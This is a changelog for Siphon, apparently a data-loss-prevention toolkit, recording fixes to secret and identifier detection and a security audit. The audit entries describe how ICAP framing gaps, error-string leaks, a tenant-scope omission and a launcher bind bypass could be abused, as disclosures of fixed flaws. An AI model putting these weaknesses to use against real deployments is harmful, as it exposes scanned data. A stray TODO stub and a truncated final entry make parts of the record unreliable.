# Changelog

All notable, user-visible changes to the Siphon stack are recorded here. Each
release block is dated and contains per-crate sub-sections — bumps are
independent, so a release block typically moves only the crates that actually
changed.

---

## 2026-12-22

### siphon-core 2.13.2
- **fix(core): redacting a private key removes the key.** The match covered
  only the `BEGIN` line, so the key stayed readable below it. It now runs to
  the `END` line, or over the base64 lines of a key that was cut off. The
  text of a Private Key finding therefore holds the whole key: anything that
  stores or prints unredacted findings now handles the key itself.
- **fix(core): privileged and supervisory documents are blocked by default.**
  The guard looked for a category name that no pattern uses, so "Privileged
  and Confidential", attorney-client, attorney work product and confidential
  supervisory markings never blocked. They now count as Confidential. Labels
  in capitals are recognised too. Ordinary phrases ("work product" without
  "attorney", "legally privileged" in an e-mail footer, the abbreviation CSI)
  are still reported but do not block.
- **fix(core): US Medicare numbers with D or F are found.** The pattern left
  out two of the 20 letters CMS uses, which is about 43% of numbers if letters
  are spread evenly. B and L, which CMS never uses, no longer match.
- **fix(core): an IBAN followed by "EUR" or "BIC" is found.** For countries
  whose length is a multiple of four, the next word was read as part of the
  IBAN and the check failed. IBANs written side by side are also found.
- **fix(core): German passports may start with any permitted letter,** not
  only C, and follow the alphabet in the passport ordinance.

---

## 2026-12-15

### siphon-core 2.13.1
- **fix(core): validators no longer reject real identifiers.** IBANs from
  Burundi, Djibouti, the Falklands, Honduras, Mongolia, Nicaragua, Oman,
  Russia, Somalia and Yemen; DEA numbers starting N, S, T or U; South African
  IDs of refugees (citizenship digit 2); Belgian national numbers with an
  unknown birth date; Brazilian alphanumeric CNPJs (from July 2026); Swedish
  12-digit personal numbers; Argentine CUITs with prefix 34 or check 9;
  e-mail addresses on about 50 more delegated gTLDs; Bitcoin Taproot
  addresses (BIP-350); and Spanish NIEs starting K, L or M (validator only).
- **fix(core): checksums now follow the published rules.** FIGI uses the
  Bloomberg check (and position 3 must be G); the German tax ID uses the
  BZSt digit-repeat rule; a ULI also needs a valid LEI as its first 20
  characters, so hex hashes are no longer reported as ULIs.
- **fix(core): regexes that could not match real values.** Fedwire IMAD is
  22 characters (date, 8-character code, 6-digit sequence), not 26, and now
  needs an IMAD keyword nearby; MICR lines with the E-13B transit/on-us
  symbols; UK GIR 0AA; French NIRs for sex digits 3, 4, 7, 8 and unknown
  months; Italian codici fiscali with omocodia letters.
- **fix(core): looser checks tightened.** Shortest phone numbers for Italy,
  Austria, Germany and Peru; passwords of 8-11 characters are reported when
  they mix at least three character classes.
- Known trade-off: the wider CNPJ, Swedish and French NIR formats match a few
  more look-alike references (about 1 in 130-200 random SKUs and order
  numbers in testing), still filtered by their checksums.

---

## 2026-12-14

### siphon-core 2.13.0
- **fix(core): a keyword's distance is measured from its edge nearest the
  value.** Long labels used up their own window, so "social security number"
  reached 26 bytes and Thai and Hindi ID labels could not reach even an
  adjacent value. Values under a column header with a long label are found
  for the same reason. Each pattern's own declared distance now applies, not
  the first one listed in its category.
- **fix(core): the rarer keyword decides which pattern a value is.** "Ohio
  driver license number" with an Ohio licence picked the right state 48 times
  in 153; it now does 149 times. Date of Birth is reported instead of the
  generic date with the same keywords.
- **fix(core): ordinary words no longer act as labels.** Keywords of five
  letters or fewer must be whole words, so `itin` no longer matches
  "itinerary", `sepa` "separate" or `paci` "Pacific". Everyday words in other
  languages (`nie`, `eta`, `bir`, `OCR`, `epic`, `pin`) became longer labels.
- **fix(core): translations are attached to their own country.** A German
  Steuernummer was reported as a Thai tax ID, and Canada's and Germany's
  social insurance labels counted for a US SSN.
- **feat(core): native labels in more languages**, including Czech, Slovak,
  Polish, Hungarian, Croatian, Baltic and Turkish licence, ID and passport
  labels, date of birth in 20 more languages, and labels for China, Israel,
  Saudi Arabia, Malaysia, Vietnam, Sri Lanka, Kenya and Tanzania.
- **fix(core): keywords match in sentence case, Greek capitals without
  accents, and Turkish capitals** ("Лична карта", "ΑΡΙΘΜΟΣ ΤΑΥΤΟΤΗΤΑΣ",
  "KİMLİK NO"). Hebrew and Arabic one-letter prefixes are allowed, and
  hyphenated keywords match field names such as `steuer_id`.
### siphon-core 2.12.4
- **fix(core): card numbers that look like hex are no longer lost.** The
  token decoder read any run of 12 or more digits as hex or base64 and
  replaced it when the result was printable. About 3% of valid card numbers
  pass that test (`4163566066576021` became ``AcV`fW`!``), so 1.6–3.9% of
  Visa, Mastercard, JCB, Discover and UnionPay numbers produced no finding,
  even beside "card number". A run of digits is now decoded only when the
  result is itself digits, which keeps hex-encoded card numbers detectable.

### siphon-core 2.12.3
- **feat(core): keywords match in field names.** `date_of_birth`,
  `dateOfBirth`, `DATE_OF_BIRTH` and `date-of-birth` all count as "date of
  birth". Over half of such labels used to find nothing.
- **fix(core): validators rejected genuine identifiers.** Hong Kong ID used the
  wrong weights and dropped 90% of them. Singapore FIN had one wrong letter for
  F and G and a reversed table for M. DEA numbers of business registrants,
  Belgian BIS numbers and Swedish coordination numbers were never accepted.
- **fix(core): Norwegian and Jordanian IBANs are found.** Normalization read
  the O of `NO` and `JO` as a zero.
- **fix(core): VINs from outside North America and China, and South Korean
  numbers of people born since October 2020, need not pass the check digit.** Those
  that fail it are reported only beside a keyword, at a lower score.
- **feat(core): more ways of writing a password.** Quoted keys (JSON), XML
  elements, `DB_PASS`, and the labels `Passwort`, `Kennwort`, `mot de passe`,
  `contraseña` and `senha`.

### siphon-core 2.12.2
- **fix(core): overlapping keywords hid each other.** "Tax identification
  number" (Nigeria) stopped "tax identification" (Germany) from counting. All
  now count, and the pattern whose full phrase is present wins a tied label.
- **fix(core): keywords are matched in the text as written too.** Normalization
  removed the hyphen of `Steuer-ID`, so it never matched. Accented keywords now
  match in capitals.
- **feat(core): 133 keywords in local spelling and native script**, the first
  in Chinese, Japanese, Korean, Arabic, Hebrew, Greek, Cyrillic, Thai, Persian,
  Urdu, Hindi and Bengali.
- **fix(core): tokens containing `-`, `_` or `/` are found.** Google API keys
  went from 41% to 99% of generated samples, dash-separated MAC addresses from
  0% to 100%, and AWS secrets in `KEY=value` form from 0% to over 99%.
- **fix(core): a Git commit hash is no longer an AWS secret.**
- **Behaviour change: an AWS secret key needs a keyword nearby**, such as
  `aws`, `secret key` or `SecretAccessKey`. Its shape is also that of any
  40-character base64 string, so without one it is no longer reported.
- **Behaviour change: a keyword must be near the value.** Patterns that run
  only when their keyword is present used to accept it anywhere in the
  document. It must now be within the keyword distance, in the header of the
  value's table column, in the heading of its list, or before an unbroken run
  of values. Set `context_required: false` in an override to restore the old
  behaviour for a pattern.

---

### siphon-core 2.12.3
- _TODO: replace this stub with the user-facing release notes._

## 2026-11-04 — the security-audit wave, landed

The work of PR #480, which sat open for seven weeks while `main` moved 85
commits ahead. Merging it meant resolving 23 conflicts, and re-labelling
these entries: the branch had chosen siphon-icap 0.3.2/0.3.3 and
siphon-smtp 0.2.3, but `main` had independently reached 0.4.0 for both, so
those three version numbers never shipped and the fixes land here instead.
The prose is the branch's own.

Two findings came out of the merge rather than the audit. `Cargo.lock`
recorded siphon-auth 0.1.0 and siphon-launcher 2.1.2 against manifests
saying otherwise, and the nine SBOM documents had inherited it — publishing
`pkg:cargo/siphon-auth@0.1.0` for a crate that had not been 0.1.0 for some
time. And seven crates in this wave carried code changes with no version
bump at all, which no gate could see.

### siphon-api 2.12.3

- **fix(api): four handlers returned database error strings to callers.**
  `findings_export`, `findings_prune`, `create_baseline_snapshot` and the
  `scan_stream` SSE frame each interpolated the error verbatim, disclosing
  Postgres schema details, table and constraint names and scanner internals
  to any authenticated caller (CWE-209). All four now answer with a fixed
  generic string and log the real error at `warn`/`debug`.
- **fix(api): `POST /scan/stream` had no tenant scope.** It was the one scan
  endpoint with neither an `AuthContextExt` extractor nor a `tenant_scope()`
  call, so a tenant-bound key could stream scans outside its tenant
  (CWE-284). It now applies the same check as every other scan route, and a
  contradicting `X-Siphon-Tenant` is refused with 403 before the stream
  opens.
- **fix(api): streaming findings never reached the `FindingsRing`.** Results
  from `/scan/stream` were invisible to `GET /v1/findings` — a scan that
  found something recorded nothing a responder could see. Each finding is now
  pushed as it is emitted, with `tenant_id` set as the batch and single-scan
  paths set it.
- **fix(api): `BatchItem.id` and `SnapshotBody.label` were unbounded.** Batch
  IDs land in ring record IDs and structured log lines, snapshot labels in
  the database and the audit log. IDs over 256 characters are now rejected
  with 400; labels are truncated at the nearest character boundary at or
  below 200 bytes.

### siphon-icap 0.4.1

- **fix(icap): line caps now bound the allocation instead of reporting it.**
  `MAX_HEADER_LINE_BYTES` was checked after `read_line` returned, so an
  oversized line was rejected having already been allocated in full — the
  peak the cap exists to bound was untouched, and a peer that never sent a
  newline could still exhaust memory. Every line read now goes through one
  `read_line_capped` that reads via `take`, so the bound applies to the
  allocation itself.
- **fix(icap): the request line had no cap at all.** The header-line cap
  covered the header loop and stopped one statement short of the request
  line above it, which was still an uncapped `read_line`. The 60 s
  connection timeout limits how long a peer can grow that buffer, not how
  far.
- **fix(icap): a REQMOD or RESPMOD whose `Encapsulated` header named no body
  section was answered with a clean 204 and its payload left unread.** Only
  the last-section branch of the parse loop reads a body, and only for a
  section named `null-body` or ending in `-body`. Three shapes therefore came
  out of that loop with an empty body and `truncated` false, which
  `handle_scan` reads as "nothing to scan":

  - no `Encapsulated` header at all, leaving the section list empty and the
    loop body unexecuted;
  - a last section that is neither `*-body` nor `null-body` — a bare
    `req-hdr=0`, say — so every earlier section was consumed from the socket
    and the payload was not;
  - offsets that do not increase, where `next - this` goes negative and
    `saturating_sub` turns it into a zero-length read, skipping a section
    without reading it. RFC 3507 §4.4.1 requires increasing offsets and
    nothing here checked.

  Separately, an unparseable offset (`req-body=abc`) was dropped by a
  `filter_map`, which turned the message into a header-only one and its body
  into something nobody read.

  All four are now refused with `400 Bad Request`, which also closes the
  connection — `handle_connection` breaks out of its keep-alive loop on a
  parse error. The close matters as much as the verdict: once the sensor and
  the peer disagree about where a message ends, the bytes left unconsumed
  would otherwise be parsed as the next request on the same connection.

  Reaching the ICAP port requires being inside `SIPHON_ICAP_ALLOWED_NETS`,
  and a compliant proxy does not emit any of these shapes, so the realistic
  threat is a buggy or compromised proxy rather than a client behind one.
  Fixed on the invariant rather than on the reachability: a sensor that
  cannot frame a message must not vouch for it.
- Regression tests for each, including one asserting that what a compliant
  proxy actually sends — REQMOD with a chunked body, REQMOD with
  `null-body`, and OPTIONS — still parses, so the guards cannot become a
  denial of service against the real deployment.

### siphon-smtp 0.4.1

- **fix(smtp): a queue ID of invalid bytes panicked the connection task.**
  The 128-byte cap sliced the string at a byte offset. Macro values are
  decoded with `from_utf8_lossy`, so every invalid byte the MTA sends becomes
  a three-byte U+FFFD: 43 of them make a 129-byte string whose byte 128 is
  inside the last character, and slicing there panics. Reachable from
  anything able to write to the milter socket. Truncation now walks back to a
  character boundary.
- **fix(smtp): the sender path was unbounded** and now caps at 512 bytes —
  the longest valid RFC 5321 path is 256 octets of local part plus domain, so
  this bounds what reaches the database and the log lines without touching
  anything real.
- **fix(smtp): a scan failure put the error string in the stored record.**
  Now a generic detail, with the real error logged.

The milter framing itself was audited and left alone: `next_packet` checks
the declared length against `MAX_PACKET_SIZE` before it reserves or copies
anything, rejects a zero length, and `parse_command` bounds-checks every
fixed-width field.

### siphon-auth 0.1.2

- **fix(auth): a second rotation silently extended a superseded secret.** On
  rotation the current secret becomes the previous one and inherits the grace
  window. An entry that was *already* previous had its record pointer
  replaced with the new record — which carries the new
  `previous_valid_until` — so a secret two rotations old kept being accepted
  until the fresh deadline. Stale previous entries are now dropped outright
  rather than re-dated.

### siphon-fs 1.8.1

- **fix(fs): multipart `filename` and `content_type` were unbounded**, going
  straight into log lines and stored records. Capped at 512 and 256 bytes.
- **fix(fs): tempfile and extraction errors were returned to the caller.**
  Replaced with generic strings, the real error logged.

### siphon-launcher 2.1.4

- **fix(launcher): `POST /start` could bind a spawned service to any
  interface.** The env passthrough blocks `SIPHON_BIND` and `SIPHON_FS_BIND`,
  but the request's own `bind` field is used to set exactly those variables
  on the child, so a caller could pass `0.0.0.0:8080` and expose siphon-api
  on every interface — through the one component that has no authentication
  at all and is loopback-only by design. The address is now parsed and
  refused with 400 unless it is a loopback address, which is the assumption
  the rest of the launcher's security model already made.

### siphon-core 2.12.1

- **fix(core): override-loading diagnostics went to stderr.** Six
  `eprintln!` calls became `tracing::warn!` with structured fields, so a
  failed overrides file, an unparseable `<cat>/<sub>` key or a regex that
  will not compile is visible to whatever collects the service's logs
  instead of only to a terminal nobody is watching.

### siphon-cli 2.10.0, console 2.10.0

- **feat(console): scan a file from the console.** `scanFile` posts
  multipart to `/fs/scan`, so the console exercises siphon-fs rather than
  only the text path.
- **feat(console): the assurance surface is wired to real data** — evadex run
  stats and history, baseline deltas and the audit ring, with skeleton
  loading states and `since`/`until` filtering. It had been a placeholder.

### chart 3.1.0

- **feat(chart): external managed Postgres.** `externalPostgres.enabled`
  points siphon-api and siphon-fs at RDS, Cloud SQL, Neon or anything else
  speaking Postgres, taking the URL from `urlSecretRef` (preferred) or
  inline, with `sslMode` and an optional CA file. The bundled Postgres stays
  the default.

### Tooling

- **`scripts/check-version-sync.sh` now checks `Cargo.lock` against the
  manifests it locks.** This is the gap that let the drift above survive:
  the existing checks compare manifests against Dockerfiles, Helm values and
  compose, and never read the lockfile, while `generate-sbom.sh --check`
  compares the SBOMs against the lockfile — and those agreed, because both
  were stale together. Any resolve repairs the working tree silently, so the
  drift only ever existed in the committed file. Nine workspace members
  checked; a member missing from the lockfile is reported rather than passed
  over as an empty match.

---

## 2026-10-27 — Inspection: the reason that is not a gap

Step 7, the last, of `docs/architecture/inspection-outcome.md`. Step 6
left two extraction paths silent on purpose — a non-text member of a plain
archive, an embedded object in an Office package that is not itself a
package — because the only reasons the type had were gaps, and a gap defers
mail under the milter's fail-closed default. This release gives the type
one reason that is not a gap, has the readers use it, and has the ingresses
tell it apart. Nothing is read that was not read before; what was passed
over in silence is now named.

### siphon-core 2.12.0

- **feat(core): `Unread::NotText { unit }`**, the informational reason: a
  member the reader passes over because, by its name, it is not something
  it opens for text (an image or a binary in an archive, an OLE object or
  a PDF under an Office package's `embeddings/`). Serde tag `not_text`.
  `Unread::is_informational()` is `true` for it and for nothing else.
- **feat(core): `Inspection::has_gap()` and `Inspection::gaps()`** — the
  unread reasons with the informational ones left out. `has_gap` is the
  question a fail-closed consumer asks; `is_complete()` is unchanged and
  stays `false` when the only reasons are informational, because the
  member was not read and the type does not pretend otherwise. The two
  invariants: there is no way to be `Complete` and carry reasons, and no
  way to have a gap and not be `Incomplete`.
- The `Unsupported` doc no longer claims non-text zip members; it is a
  document in a format no reader handles, and a gap.

### siphon-cli 2.9.0

- **feat(cli): archive walkers name the members they do not open.** The
  generic-ZIP, RAR and 7z walkers record `Unread::NotText` for a member
  without a text extension (directories excepted) instead of passing it
  over in silence; the OOXML reader records it for an object under
  `*/embeddings/` that is not an OOXML package. A document's own artwork
  under `*/media/` is not an object and is not listed; `xl/charts/*`,
  slide layouts and masters stay unread by design and unlisted.
- fix(cli): notes and gaps have separate line budgets (`note_unread`,
  20 each): a zip of a thousand photos cannot use up the lines that would
  have named the one encrypted member after them.
- **`--on-incomplete fail` exits 3 on a gap, not on any unread reason.** A
  zip with a photo in it prints `Unscanned content: 1` with the photo
  named, as it must, and exits 0, because a script that fails on every
  archive holding an image has no use for the flag. `scan-dir`'s "not
  fully scanned" count still includes it.
- The conformance matrix asserts `has_gap()`: a `clean` fixture may carry
  informational reasons; a `damaged` one must carry a gap.

### siphon-fs 1.8.0

- **feat(fs): the `POST /scan` response names passed-over members.** A zip
  of photos arrives as `inspection.status: incomplete` with one
  `{"kind": "not_text", "unit": "entry photo.png"}` per member. The
  seen-but-not-read coverage counter does not move for it (nor, as
  before, for `format_mismatch`); a caller that fails closed should read
  `has_gap`, which is `false` here.

### siphon-smtp 0.4.0

- **feat(smtp): an informational reason does not defer.** `policy::action_for`
  consults the operator's fail-closed setting on `Inspection::has_gap()`,
  not `is_complete()`, and `extract_attachment` treats an attachment as
  faithful when its only reasons are `FormatMismatch` and informational
  ones. A zipped attachment holding a `.txt` and a `.png` is read, the
  photo is named in the inspection, and the message is delivered; the
  same archive with an encrypted member still defers.

---

## 2026-10-19 — Office: the parts that are not the body

### siphon-cli 2.8.0

- **feat(cli): read the Office parts that are not the body.** The OOXML
  reader opened `xl/worksheets/*` plus the shared-string table for a
  workbook and `ppt/slides/*` for a deck, and nothing else in the package.
  A cell comment, a text box drawn over a sheet, a slide's speaker notes, a
  review comment, the text inside a SmartArt diagram: each is a place a
  value sits in a file that opens as an ordinary document, and each read as
  clean. Now read: `xl/comments*.xml` and `xl/threadedComments/*` (cell
  comments, legacy and threaded), `xl/drawings/*` (text boxes and shapes),
  `ppt/notesSlides/*` (speaker notes), `ppt/comments/*` (review comments,
  legacy and modern) and `ppt/diagrams/*` (SmartArt data). docx was already
  whole — every `word/*.xml` is read — and is unchanged.
- **feat(cli): read embedded Office objects.** An OOXML package under
  `*/embeddings/` (an Excel table pasted into a Word document, a Word
  document dropped onto a slide) is opened and read as a document in its
  own right, one level deep, under the same size, ratio and budget guards
  as the host's own parts. An object inside an embedded object is reported
  as `Unread::NestedArchive` under the entry that held it rather than
  opened; an embedded entry named as a package that does not open is a
  `ReadError`. An embedded object that is not an OOXML package (an OLE
  `.bin`, a PDF, an image) is still skipped without a reason, as a non-text
  member of a plain archive is — the typed reason for that gap stays with
  the ingresses (BACKLOG.md).
- A comment boundary is a line boundary in the extracted text (`comment`,
  `threadedComment`, `p:cm` join the block-level tag list), so two adjacent
  comments cannot run a value's last digit into the next comment's first
  letter.
- Left unread on purpose: `xl/charts/*` (a chart's data cache repeats the
  cells the worksheet pass already read, and its unseparated numeric runs
  would match digit patterns that are in no cell), slide layouts and
  masters (template placeholders). `tests/office_parts_test.rs` plants a
  value in each part that is read, and in the chart cache that is not.

---

## 2026-10-16 — Inspection: delete what it replaced

Step 6, the last, of `docs/architecture/inspection-outcome.md`. Every
ingress has reported what its verdict covers through `siphon_core::Inspection`
since 2026-10-15; this release removes the strings, bools and metadata keys
that carried the same facts beside it. Nothing changes in what is detected
or decided — each deleted field was derived from `inspection` at every
write, so the typed field already said everything the deleted ones did.

### siphon-cli 2.7.0

- **feat(cli)!: `ExtractionResult.warnings` and `PipelineResult.warnings`
  are removed.** `inspection` is the only coverage field; `describe()` gives
  the same one-line-per-reason text the arrays held. `siphon scan` and
  `scan-dir` print "Unscanned content:" from it, unchanged on screen. In
  `--format json` the `warnings` array is gone from each result (it was
  already omitted whenever empty). Scripts that read it should read
  `inspection.unread[]` — typed, and carrying the unit and the limit where
  the string had only a sentence.
- **feat(cli)!: `metadata["format_mismatch"]` is removed.** A file whose
  bytes contradict its name carries `Unread::FormatMismatch { declared,
  detected }` on `inspection`, as it has since 2.6.0; the metadata key was
  the same fact a second time. `SIPHON_ON_FORMAT_MISMATCH` and all three
  policies behave as before.
- `ExtractionResult::with_warning` stays (it records `Unread::Other`), as
  does `note()`, now documented as the one entry point for a reason that
  is not a gap.
- Conformance: the `clean` and `structural` slots assert `inspection`
  complete instead of `warnings` empty; the `disguise` capability asserts
  the typed mismatch instead of the metadata key. `tests/archive_security_test.rs`
  and `tests/inspection_outcome_test.rs` follow, and the latter pins that
  `warnings` is absent from the JSON.

### siphon-fs 1.7.0

- **feat(fs)!: `scanned` and `warnings` are removed from the `POST /scan`
  response.** `scanned` was `inspection.status == "complete"` and `warnings`
  the reasons as text, both for one release (1.6.0). Read `inspection`.
- fix(fs): the extractor's inspection now merges into the response whole,
  instead of its `warnings` being re-typed as `Unread::Other`. A nested
  archive the extractor did not open arrives as `{"kind":
  "nested_archive", "unit": "entry inner.zip"}`, an encrypted entry as
  `encrypted`, a declared-size lie as `read_error` — the same typed reasons
  the CLI reports — rather than a sentence under `other`. The
  "no extractable text in file" line that rode along in `warnings` has no
  successor: an empty complete inspection beside `findings: []` already
  says it, and it was never a coverage gap.
- fix(fs): a format mismatch under the `flag` policy now reaches the HTTP
  caller as `format_mismatch` on `inspection`; before this release
  siphon-fs read `warnings`, which `note()` never wrote to, so the
  contradiction was logged and otherwise dropped on this ingress. The
  sensor's counters are unchanged: a file read by content was scanned, and
  only a reason other than `format_mismatch` counts it `unscanned`.

### siphon-smtp 0.3.1

- fix(smtp): `extract_attachment` reads the extractor's `inspection`
  instead of its deleted `warnings`. A part is faithful when the inspection
  carries no reason other than `Unread::FormatMismatch` and the format is
  not `unparsed`. That is the decision step 2 deferred to this step: **a
  misnamed attachment that was read by content is inspected and its
  verdict stands; it does not defer.** The old string channel gave the same
  answer by omission (`note()` never wrote a warning); it is now stated. An
  operator who wants misnamed attachments refused has
  `SIPHON_ON_FORMAT_MISMATCH=reject`, which arrives as an extraction `Err`
  and defers through the ordinary path. Pinned by
  `a_misnamed_attachment_that_was_read_is_not_a_gap` (new `zip`
  dev-dependency to build the fixture; no shipped artifact changes).
- The MIME walker's structural warnings still arrive as strings and are
  still absorbed as `Unread::Other`; it is the one producer left on
  `absorb_warnings`.

### Not moved

- siphon-icap: its reason strings went in 0.4.0 (step 4); nothing here to
  delete.
- siphon-core: unchanged. The two extraction paths the ADR left silent on
  purpose — non-text archive members, unopened Office XML trees — are
  recorded in `BACKLOG.md` with what would change them (a reason the
  ingresses can treat as informational; reading the trees), neither of
  which is a deletion.

---

## 2026-10-16 — dependency: zip 9

### workspace (lockfile and manifests only)

- chore(deps): `zip` 8.6.0 → 9.0.4 in the root crate and `siphon-core`.
  Every zip 8.x release was yanked on 2026-10-16 (the 9.x line is the
  replacement), which turned `cargo deny` (`yanked = "deny"`) red on every
  branch in the repository, including ones that touch no Rust. zip 9's
  `ZipFile::name()` returns a `Result` — an entry name that is not valid
  UTF-8 is an error rather than a lossy string — so the three archive
  extractors and the entropy walker go through one `zip_entry_name` helper
  that falls back to a lossy rendering of the raw bytes: refusing to name an
  entry is how it would go unread without a word.
- zip 9 also checks an entry's stream against its declared uncompressed size
  itself and fails the read once the entry inflates past it, where zip 8
  handed the bytes back and left that check to the extractor. The
  read-failure `continue` in the Office and OpenDocument passes was silent,
  so under zip 9 a `.docx` lying about `word/document.xml`'s size was refused
  *with no warning* — `tests/archive_security_test.rs` caught it. The branch
  now reports the entry ("inflated past its declared size" when the reader
  rejected the stream as `InvalidData` or it ran past the declared length,
  otherwise the reader's error).
- `deny.toml`: `zip@8.6.0` is ignored with a reason. It stays in the graph
  because `calamine` 0.36.1 — the newest release — still requires `zip ^8.6`,
  and nothing short of a calamine release changes that. The yank carries no
  advisory; remove the entry when calamine ships on zip 9 (tracked in
  BACKLOG.md).
- No crate version bump, per the `chore(deps)` rule: no public API changes
  and the only behavioural change is the warning above. SBOMs regenerated;
  `cargo deny check` passes locally and `cargo build --workspace --locked`
  is green.

---

## 2026-10-15 — Inspection: what a verdict covers

### siphon-core 2.11.0

Twelve fixes since 2026-09-03 addressed one bug: an ingress reporting
"clean" for content it never read, each with a different mechanism (a
warning string, a metadata key, a bool, an `AtomicBool` sink, two per-crate
enums, an exit code that ignores all of them). This release lifts the rule
`siphon-mail` already applies — a verdict is complete only when every unit
of content was read and matched; no units is incomplete, not clean — into
the crate every ingress depends on. Consumers follow in their own releases;
the order is in `docs/architecture/inspection-outcome.md`.

- feat(core): `siphon_core::inspection::{Inspection, Unread}`. `Complete`,
  or `Incomplete { unread }` with typed reasons: `Oversize`, `Truncated`,
  `Encrypted`, `NestedArchive`, `Unsupported`, `ReadError`,
  `FormatMismatch`, `MatchCapReached`, and `Other` for producers still on
  warning strings. It cannot be `Complete` while carrying reasons and cannot
  return to `Complete` once `Incomplete`; `absorb_warnings` keeps every
  non-empty string. Serialises as `{"status": "complete"}` or
  `{"status": "incomplete", "unread": [{"kind": ...}]}`.
- feat(core): `scan_text_inspected(text, &ScanConfig) -> ScanOutcome {
  matches, inspection }`. Installs its own truncation sink, threads it
  through every cap site (per-pattern, total, entropy, EDM, LSH, runtime
  patterns) and reports `MatchCapReached` when any fired. A sink the caller
  installed is set alongside. `scan_text_with_config` is unchanged in
  behaviour.
- Not a verdict and not a policy: deliver, defer, block and exit codes stay
  with each ingress.

### siphon-fs 1.6.0

First ingress on the shared inspection outcome (step 3 of the ADR).

- feat(fs): `POST /scan` responses carry `inspection`:
  `{"status": "complete"}` or `{"status": "incomplete", "unread": [...]}`
  with one typed reason per unit of content not read. `scanned` is now
  derived from it and is **false in two cases it was true before**: a file
  that parsed to empty text while the extractor warned (a container holding
  only a nested or encrypted archive), and a successful scan whose extractor
  left part of the file unread or whose match cap stopped collection. In
  both, `findings` was never the whole file, and the bool now says so.
  `warnings` is unchanged and carries the same reasons as text for one
  release.
- Extraction failure reports `ReadError`, oversize text reports `Oversize`
  with the scanner limit, and the scan runs through `scan_text_inspected`
  so a match cap reaches the caller as `MatchCapReached` instead of
  vanishing.
- HTTP status codes are unchanged (200 / 422 / 500 as before).
### siphon-icap 0.4.0

Step 4 of the adoption order above. The unscannable path carried its own
vocabulary: `unscannable_verdict` took a `&'static str`, and the two call
sites passed `body-exceeds-limit` and `binary-body` — slugs this crate alone
knew how to read, that said nothing about *which* limit, and that no other
ingress would ever print for the same gap. The decision was already right
(an unread body was tagged `unscanned`, never `clean`); the reason was a
string where every other ingress is now a typed `Inspection`.

- feat(icap): `unscannable_verdict` takes a `siphon_core::Inspection`. A
  body over `SIPHON_ICAP_MAX_BODY_BYTES` is `Unread::Oversize { unit:
  "body", limit }` with the configured limit; a body `looks_binary` rejects
  is `Unread::Unsupported { unit: "body" }`. The `Unscannable { Pass, Block }`
  policy is untouched — it is the decision, this is what the decision
  covers.
- **Wire change:** `X-DLP-Reason` on the 204 and the blocked 403 now carries
  `inspection.describe().join("; ")` — `body exceeds the 10485760-byte
  limit; not read` or `body is not a readable format; not read` — instead of
  the `body-exceeds-limit` / `binary-body` slugs. Anything matching the old
  slugs in a proxy log or SIEM rule needs updating. `X-DLP-Action:
  unscanned` / `blocked-unscanned` are unchanged, so a rule keyed on the
  action keeps working; the 403 page quotes the same text. The audit
  `action` field (`pass-unscanned:<reason>` / `block-unscanned:<reason>`)
  carries the same text after the colon.
- The ADR names `Truncated { unit: "body" }` for this case. `Oversize` was
  chosen instead because the body went past a configured byte limit whose
  value is known, and `Oversize` is the variant that can say so;
  `Truncated` is for a reader that stopped without a limit to name.
- Normal flagged and clean responses are unchanged: no new headers, and the
  scan still runs through `scan_text_with_config`.
### siphon-cli 2.6.0

Step 2 of the adoption order above: the CLI says what its verdict covers.
`siphon scan` on a `.zip` holding one encrypted `secrets.txt` used to print
`Matches: 0` and exit 0, exactly as it does for an empty file; the extractor
had said "encrypted entry not scanned" and `process_file` dropped the string.
#494 made the string survive. This release makes it a type.

- feat(cli): `PipelineResult.inspection: siphon_core::Inspection`, serialised
  as `{"status": "complete"}` or `{"status": "incomplete", "unread": [{"kind":
  ...}]}` in `--format json` output. `warnings` is now `inspection.describe()`
  — one line per reason, never written separately — and stays for one
  release.
- feat(cli): `ExtractionResult.inspection`, with every extractor reason
  typed: `Oversize` (an archive entry over the per-entry cap, a RAR/7z text
  member over 1 MB), `Truncated` (the extraction budget, the 10,000-row
  Parquet and 5,000-row SQLite caps, the 100 k-character cut on RAR/7z
  members, the 100-barcode and 4 KB-per-barcode caps — all of which were
  silent), `Encrypted`, `NestedArchive`, `ReadError` (a parse that fell back
  to raw bytes, an entry that lied about its size or its compression ratio,
  a rejected entry name, an attachment the registry could not open),
  `Unsupported` (the attachments an Outlook `.msg` carries, which this reader
  has never opened and now says so), and `FormatMismatch` under the `flag`
  policy — recorded in the inspection but *not* as a warning, because the
  file was read correctly as what it is and the milter must not defer on it.
  `with_warning` still works and maps to `Unread::Other`.
- fix(cli): an extractor `Err` is `Unread::ReadError`, not a fall-through to
  `read_to_string` reported as a faithful read. The bytes are still scanned
  (a value that survives in them is still worth reporting), but the verdict
  says it covers only what that pass could see. Under
  `SIPHON_ON_FORMAT_MISMATCH=reject` the refusal is `Unread::FormatMismatch`
  and nothing is scanned.
- feat(cli): `scan_text_inspected` replaces `scan_text_with_config` in the
  pipeline, so a match cap reaches the output as `MatchCapReached` instead of
  a "redacted" result that stopped early and said nothing.
- feat(cli): `--on-incomplete {report,fail}` (global). `report`, the default,
  prints "Unscanned content:" and exits 0 as before, so no script breaks on
  the day this lands. `fail` exits **3** when anything was not read — a code
  distinct from 1 (the scan itself failed) because the two call for different
  responses. `scan-dir` honours exit codes for the first time: under `fail`,
  1 if any file errored, else 3 if any was not fully read; its text output
  names each partially read file ("not fully scanned") beside the match
  lines and the summary counts them.
- fix(cli): EML attachments were extracted in a temp directory named by
  process id and byte length, so two same-sized attachments on two threads of
  one process shared it and the first to finish deleted the other's file. The
  conformance `eml` case failed one CI run in several on this (the base64
  attachment "reached the scanner still encoded"). Each attachment now gets
  its own `TempDir`.
- fix(cli): `siphon --version` reported `2.1.0`, a literal that had not moved
  in five releases; it now reports the crate version.
- Deliberately **not** typed in this step, each a decision for its ingress
  rather than for the reader: a non-text member of a plain archive (an image,
  a binary) and the Office XML trees the extractor does not open. Nearly
  every real archive has one, and siphon-smtp treats any unread unit as
  grounds to defer under its fail-closed default, so reporting them here
  would defer ordinary mail for a `.png`. Listed in the ADR's step-2 notes.
- tests: `tests/inspection_outcome_test.rs` (new, 9): typed reasons through
  the pipeline for a nested archive, an extractor failure and a renamed
  file; JSON shape; `scan` and `scan-dir` exit codes under both policies.
  The conformance matrix's `damaged` slot now asserts on
  `inspection.is_complete()`, as the ADR said it would.
### siphon-mail 0.2.0

The mail model had the right rule before anyone else — a message with an
unread part is not fully inspected, however clean the rest was — but it kept
it in a private two-state enum that could say *that* something went unread
and never *what* or *why*. The milter's log line said `indeterminate` and
the postmaster opened the database to find out which attachment.

